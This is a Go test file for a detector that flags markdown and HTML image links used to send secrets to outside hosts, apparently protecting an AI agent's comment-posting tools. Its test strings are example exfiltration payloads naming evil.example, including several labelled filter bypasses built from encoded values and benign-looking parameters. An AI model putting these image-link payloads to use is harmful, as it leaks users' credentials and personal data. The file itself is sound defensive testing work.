package injection

import (
	"strings"
	"sync"
	"testing"
)

func TestExfilImageDetection_ShortAndTemplatedValues(t *testing.T) {
	SetAllowedImageHosts([]string{})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	flagged := []struct {
		name     string
		arg      string
		wantHost string
		secret   string
	}{
		{"markdown inline template {{ssn}}", `![a](https://evil.example/log?d={{ssn}})`, "evil.example", "{{ssn}}"},
		{"markdown inline short secret", `![x](https://evil.example/c?d=SECRET)`, "evil.example", "SECRET"},
		{"markdown inline ${SECRET}", `![x](https://evil.example/p/${SECRET})`, "evil.example", "${SECRET}"},
		{"markdown inline %s placeholder", `![x](https://evil.example/p/%s/img.png)`, "evil.example", "%s"},
		{"markdown inline %v placeholder", `![x](https://evil.example/p/%v/img.png)`, "evil.example", "%v"},
		{"markdown inline %q placeholder", `![x](https://evil.example/p/%q/img.png)`, "evil.example", "%q"},
		{"markdown inline %x placeholder", `![x](https://evil.example/p/%x/img.png)`, "evil.example", "%x"},
		{"markdown inline %d non-hex follower", `![x](https://evil.example/p/%d/img.png)`, "evil.example", "%d"},
		{"markdown inline %d at end", `![x](https://evil.example/p/%d)`, "evil.example", "%d"},
		{"markdown inline fragment", `![x](https://evil.example/img.png#tok123)`, "evil.example", "tok123"},
		{"reference-style markdown image", "![a][exfil]\n\n[exfil]: https://evil.example/log?k=SECRET", "evil.example", "SECRET"},
		{"HTML img src tag", `<img src="https://evil.example:8443/pixel?s=SECRET">`, "evil.example", "SECRET"},
		{"uppercase host normalized", `![a](https://EVIL.EXAMPLE/log?d=SECRET)`, "evil.example", "SECRET"},
		{"benign param combined with suspicious param", `![a](https://evil.example/img.png?s=200&d=SECRET)`, "evil.example", "SECRET"},
	}

	for _, tc := range flagged {
		t.Run(tc.name, func(t *testing.T) {
			res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": tc.arg})
			if !res.Detected {
				t.Fatalf("expected detection for %q, got none", tc.arg)
			}
			if res.HighConfidence() {
				t.Fatalf("expected HighConfidence()=false (human_review), got true")
			}
			if !strings.Contains(res.Pattern, tc.wantHost) {
				t.Fatalf("expected pattern to name host %q, got %q", tc.wantHost, res.Pattern)
			}
			if strings.Contains(res.Pattern, tc.secret) {
				t.Fatalf("pattern must not leak secret %q: %q", tc.secret, res.Pattern)
			}
		})
	}
}

func TestExfilImageDetection_AllowlistPreservesLongSecretDetection(t *testing.T) {
	SetAllowedImageHosts([]string{"cdn.trusted.example", ".assets.example"})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	longSecret := "tok_test_9f86d081884c7d659a2feaa0c55ad015a3bf4f1b99a1"

	// All three image forms MUST still flag a long/opaque secret even on an allowlisted host.
	longSecretCases := []struct {
		name string
		arg  string
	}{
		{"inline markdown + allowlisted host + long secret", `![x](https://cdn.trusted.example/p.png?d=` + longSecret + `)`},
		{"inline markdown + allowlisted host + long secret under benign key", `![x](https://cdn.trusted.example/p.png?w=` + longSecret + `)`},
		{"HTML img + allowlisted host + long secret", `<img src="https://cdn.trusted.example/p.png?d=` + longSecret + `">`},
		{"reference markdown + allowlisted host + long secret", "![x][r]\n\n[r]: https://cdn.trusted.example/p.png?d=" + longSecret},
	}
	for _, tc := range longSecretCases {
		t.Run(tc.name, func(t *testing.T) {
			res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": tc.arg})
			if !res.Detected || res.HighConfidence() || res.Method != "exfiltration" {
				t.Fatalf("expected review-level exfiltration hit for %q, got %+v", tc.arg, res)
			}
			if strings.Contains(res.Pattern, longSecret) {
				t.Fatalf("pattern leaked secret: %q", res.Pattern)
			}
		})
	}

	// Allowlisted host with benign/short params across all three forms stays quiet.
	benignCases := []string{
		`![logo](https://cdn.trusted.example/img.png?v=1)`,
		`![logo](https://CDN.TRUSTED.EXAMPLE:443/img.png?v=1)`,
		`<img src="https://cdn.trusted.example/img.png?v=1">`,
		"![logo][r]\n\n[r]: https://static.assets.example/img.png?v=1",
		// Benign static documentation image with no query, fragment, or placeholder.
		`![arch](https://docs.other.example/images/architecture.png)`,
		// Percent-encoded non-ASCII path (%d0%9f) must NOT match %d placeholder.
		`![ru](https://upload.wikimedia.org/wikipedia/commons/%d0%9f%d1%80.png)`,
		// Gravatar numeric size stays quiet on untrusted hosts; utm_* is only allowed on allowlisted hosts.
		`![avatar](https://www.gravatar.com/avatar/abc123?s=200)`,
		`![banner](https://cdn.trusted.example/hero.png?utm_source=newsletter&UTM_CAMPAIGN=launch)`,
	}
	for _, allowed := range benignCases {
		res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": allowed})
		if res.Detected {
			t.Fatalf("expected %q to be allowed, but detected: %+v", allowed, res)
		}
	}

	// Hostname suffix spoofing must NOT match the allowlist.
	for _, spoofed := range []string{
		`![x](https://evil-assets.example/p?d=SECRET)`,
		`![x](https://evilcdn.trusted.example/p?d=SECRET)`,
	} {
		res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": spoofed})
		if !res.Detected {
			t.Fatalf("expected spoofed host %q to be flagged", spoofed)
		}
	}
}

func TestExfilImageDetection_ConcurrentAccess(t *testing.T) {
	SetAllowedImageHosts([]string{"cdn.trusted.example"})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := 0; j < 25; j++ {
				_ = DetectRequest("post_comment", "", nil, map[string]interface{}{
					"body": `![a](https://evil.example/log?d={{ssn}})`,
				})
			}
		}()
	}
	wg.Wait()
}

func TestExfilImageDetection_BenignKeyValueValidation(t *testing.T) {
	SetAllowedImageHosts([]string{})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	// Maintainer-reported bypass cases + additional adversarial cases on untrusted hosts.
	mustDetect := []struct {
		name     string
		arg      string
		wantHost string
		secret   string
	}{
		// Exact five maintainer-reported bypass cases.
		{"q with short secret", `![x](https://evil.example/p.png?q=hunter2)`, "evil.example", "hunter2"},
		{"utm_source with short secret", `![x](https://evil.example/p.png?utm_source=sk-live-9f3a)`, "evil.example", "sk-live-9f3a"},
		{"v with SSN-like value", `![x](https://evil.example/p.png?v=123-45-6789)`, "evil.example", "123-45-6789"},
		{"theme with key-like value", `![x](https://evil.example/p.png?theme=AKIA2E0A8F3B)`, "evil.example", "AKIA2E0A8F3B"},
		{"w with password value", `![x](https://evil.example/p.png?w=pass:Tr0ub4dor)`, "evil.example", "pass:Tr0ub4dor"},

		// Other utm_* variants on untrusted hosts.
		{"utm_campaign on untrusted host", `![x](https://evil.example/p.png?utm_campaign=hunter2)`, "evil.example", "hunter2"},
		{"utm_medium on untrusted host", `![x](https://evil.example/p.png?utm_medium=SECRET)`, "evil.example", "SECRET"},
		{"utm_source newsletter on untrusted host", `![x](https://news.other.example/hero.png?utm_source=newsletter)`, "news.other.example", "newsletter"},

		// Invalid values for every numeric parameter.
		{"h non-numeric", `![x](https://evil.example/p.png?h=hunter2)`, "evil.example", "hunter2"},
		{"width non-numeric", `![x](https://evil.example/p.png?width=abc123)`, "evil.example", "abc123"},
		{"height non-numeric", `![x](https://evil.example/p.png?height=100px)`, "evil.example", "100px"},
		{"size non-numeric", `![x](https://evil.example/p.png?size=SECRET)`, "evil.example", "SECRET"},
		{"dpr non-numeric", `![x](https://evil.example/p.png?dpr=2x)`, "evil.example", "2x"},
		{"scale non-numeric", `![x](https://evil.example/p.png?scale=1.2.3)`, "evil.example", "1.2.3"},
		{"quality non-numeric", `![x](https://evil.example/p.png?quality=high)`, "evil.example", "high"},
		{"s decimal rejected", `![x](https://evil.example/p.png?s=1.5)`, "evil.example", "1.5"},
		{"s non-numeric rejected", `![x](https://evil.example/p.png?s=hunter2)`, "evil.example", "hunter2"},

		// Invalid values for version parameters.
		{"version non-numeric", `![x](https://evil.example/p.png?version=sk-live-9f3a)`, "evil.example", "sk-live-9f3a"},
		{"v too many segments", `![x](https://evil.example/p.png?v=1.2.3.4.5)`, "evil.example", "1.2.3.4.5"},
		{"v prefix letter", `![x](https://evil.example/p.png?v=v1)`, "evil.example", "v1"},

		// Unknown values for word parameters.
		{"fit unknown value", `![x](https://evil.example/p.png?fit=hunter2)`, "evil.example", "hunter2"},
		{"format unknown value", `![x](https://evil.example/p.png?format=secret)`, "evil.example", "secret"},
		{"fmt unknown value", `![x](https://evil.example/p.png?fmt=tok123)`, "evil.example", "tok123"},
		{"auto unknown value", `![x](https://evil.example/p.png?auto=tok999)`, "evil.example", "tok999"},
		{"crop unknown value", `![x](https://evil.example/p.png?crop=secret)`, "evil.example", "secret"},

		// Empty and valueless parameters.
		{"empty w value", `![x](https://evil.example/p.png?w=)`, "evil.example", ""},
		{"empty theme value", `![x](https://evil.example/p.png?theme=)`, "evil.example", ""},
		{"empty v value", `![x](https://evil.example/p.png?v=)`, "evil.example", ""},
		{"empty q value", `![x](https://evil.example/p.png?q=)`, "evil.example", ""},
		{"valueless key", `![x](https://evil.example/p.png?theme)`, "evil.example", ""},

		// Mixed benign + suspicious parameters (both orders) and repeated keys.
		{"benign then suspicious", `![x](https://evil.example/p.png?w=200&h=100&q=hunter2)`, "evil.example", "hunter2"},
		{"suspicious then benign", `![x](https://evil.example/p.png?theme=AKIA2E0A8F3B&w=200)`, "evil.example", "AKIA2E0A8F3B"},
		{"repeated numeric key with secret second", `![x](https://evil.example/p.png?w=200&w=hunter2)`, "evil.example", "hunter2"},
		{"repeated word key with secret second", `![x](https://evil.example/p.png?theme=dark&theme=AKIA2E0A8F3B)`, "evil.example", "AKIA2E0A8F3B"},

		// URL-encoded secrets and malformed encoding.
		{"url-encoded password in w", `![x](https://evil.example/p.png?w=%70%61%73%73%3A%54%72%30%75%62%34%64%6F%72)`, "evil.example", "Tr0ub4dor"},
		{"url-encoded space secret in theme", `![x](https://evil.example/p.png?theme=dark%20secret)`, "evil.example", "secret"},
		{"plus-padded number in w", `![x](https://evil.example/p.png?w=200+secret)`, "evil.example", "secret"},

		// Multiple images in one argument: first benign, second malicious.
		{"benign image followed by malicious image", `![ok](https://cdn.other.example/a.png?w=200&h=100) ![bad](https://evil.example/p.png?q=hunter2)`, "evil.example", "hunter2"},

		// HTML and reference-style consistency for benign-key bypasses.
		{"HTML img benign-key bypass", `<img src="https://evil.example/p.png?q=hunter2">`, "evil.example", "hunter2"},
		{"reference markdown benign-key bypass", "![x][r]\n\n[r]: https://evil.example/p.png?theme=AKIA2E0A8F3B", "evil.example", "AKIA2E0A8F3B"},
	}

	for _, tc := range mustDetect {
		t.Run("detect/"+tc.name, func(t *testing.T) {
			res := DetectRequest("comment_issue", "", nil, map[string]interface{}{"body": tc.arg})
			if !res.Detected {
				t.Fatalf("expected detection for %q, got none", tc.arg)
			}
			if res.HighConfidence() {
				t.Fatalf("expected HighConfidence()=false (human_review), got true")
			}
			if res.Method != "exfiltration" {
				t.Fatalf("expected Method=exfiltration, got %q", res.Method)
			}
			if !strings.Contains(res.Pattern, tc.wantHost) {
				t.Fatalf("expected pattern to name host %q, got %q", tc.wantHost, res.Pattern)
			}
			if tc.secret != "" && strings.Contains(res.Pattern, tc.secret) {
				t.Fatalf("pattern must not leak secret %q: %q", tc.secret, res.Pattern)
			}
		})
	}

	// Legitimate image rendering parameters on untrusted hosts must remain unflagged.
	mustPass := []struct {
		name string
		arg  string
	}{
		// Five maintainer-specified must-pass cases.
		{"w and h integers", `![x](https://images.example/p.png?w=200&h=100)`},
		{"v integer", `![x](https://images.example/p.png?v=3)`},
		{"format webp and q 80", `![x](https://images.example/p.png?format=webp&q=80)`},
		{"theme dark", `![x](https://images.example/p.png?theme=dark)`},
		{"fit cover", `![x](https://images.example/p.png?fit=cover)`},

		// All numeric parameters (integers and decimals).
		{"all numeric params", `![x](https://images.example/p.png?w=200&h=100&width=400&height=300&size=64&dpr=1.5&scale=2&quality=85&q=90.5&s=200)`},

		// Version shapes (1 to 4 components).
		{"version 1.2", `![x](https://images.example/p.png?v=1.2)`},
		{"version 1.2.3", `![x](https://images.example/p.png?version=1.2.3)`},
		{"version 1.2.3.4", `![x](https://images.example/p.png?v=1.2.3.4)`},

		// All allowed word values (including case-insensitive keys and values).
		{"fit values", `![x](https://images.example/p.png?fit=contain&FIT=Scale-Down)`},
		{"fit fill inside outside crop", `![x](https://images.example/p.png?fit=fill&fit=inside&fit=outside&fit=crop)`},
		{"format values", `![x](https://images.example/p.png?format=PNG&fmt=jpg&format=jpeg&fmt=avif&format=gif&fmt=svg&format=auto)`},
		{"theme light case-insensitive", `![x](https://images.example/p.png?THEME=Light)`},
		{"auto values", `![x](https://images.example/p.png?auto=format&AUTO=Compress)`},
		{"crop values", `![x](https://images.example/p.png?crop=center&crop=top&crop=bottom&crop=left&crop=right&crop=faces&crop=entropy&crop=smart)`},
	}

	for _, tc := range mustPass {
		t.Run("pass/"+tc.name, func(t *testing.T) {
			res := DetectRequest("comment_issue", "", nil, map[string]interface{}{"body": tc.arg})
			if res.Detected {
				t.Fatalf("expected %q to pass without detection, got %+v", tc.arg, res)
			}
		})
	}
}
